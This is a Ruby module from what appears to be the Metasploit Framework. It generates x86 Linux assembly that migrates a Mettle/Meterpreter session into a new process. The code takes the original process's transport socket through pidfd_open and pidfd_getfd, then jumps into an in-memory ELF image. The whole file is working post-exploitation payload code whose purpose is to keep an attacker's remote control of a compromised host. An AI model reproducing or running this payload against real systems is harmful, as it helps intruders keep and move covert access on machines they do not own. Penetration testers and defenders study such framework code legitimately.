# -*- coding: binary -*-
# frozen_string_literal: true

require 'rex/elfparsey'

module Msf
  # Payload that supports socket-preserving migrations on x86.
  module Payload::Linux::X86::MigrateTcp
    include Msf::Payload::Linux::X86::Migrate

    #
    # Duplicates the source Mettle transport and starts a Mettle process image.
    # @param opts [Hash] Options containing the ELF process image in :payload
    # @return [String] Assembly for the child process
    #
    def generate_migrate(opts = {})
      entry_offset = elf_entry_point(opts.fetch(:payload))

      %(
      mov ebp, [esp + 12]        ; migration pipe descriptors
      pop ebx                    ; source Mettle pid
      xor ecx, ecx
      mov eax, 434               ; pidfd_open(pid, 0)
      int 0x80
      test eax, eax
      js migrate_failed

      pop ecx                    ; source transport fd
      mov ebx, eax               ; source Mettle pidfd
      xor edx, edx
      mov eax, 438               ; pidfd_getfd(pidfd, fd, 0)
      int 0x80
      test eax, eax
      js migrate_failed

      mov edi, eax               ; duplicated transport fd
      mov eax, 6                 ; close source Mettle pidfd
      int 0x80
      pop esi                    ; process image address
      pop ebp                    ; migration pipe descriptors

      and esp, -16
      sub esp, 4                 ; align the argc=3 initial stack
      push 0x6d                  ; argv[0] = "m"
      mov ecx, esp

      xor ebx, ebx
      push ebx                   ; AT_NULL value
      push ebx                   ; AT_NULL type
      push esi                   ; AT_BASE value
      push 7                     ; AT_BASE type
      push ebx                   ; envp terminator
      push ebx                   ; argv terminator
      push ebp                   ; argv[2] = migration pipe descriptors
      push edi                   ; argv[1] = transport fd
      push ecx                   ; argv[0]
      push 3                     ; argc

      add esi, #{entry_offset}
      jmp esi

    migrate_failed:
      neg eax                    ; report the failed syscall's errno
      sub esp, 4
      mov dword [esp], eax
      mov ebx, dword [ebp]       ; readiness pipe
      mov ecx, esp
      mov edx, 4
      mov eax, 4                 ; write(ready_fd, &errno, 4)
      int 0x80
      mov eax, 1                 ; exit(1)
      mov ebx, 1
      int 0x80
    )
    end

    private

    def elf_entry_point(payload)
      Rex::ElfParsey::Elf.new(Rex::ImageSource::Memory.new(payload)).elf_header.e_entry
    end
  end
end
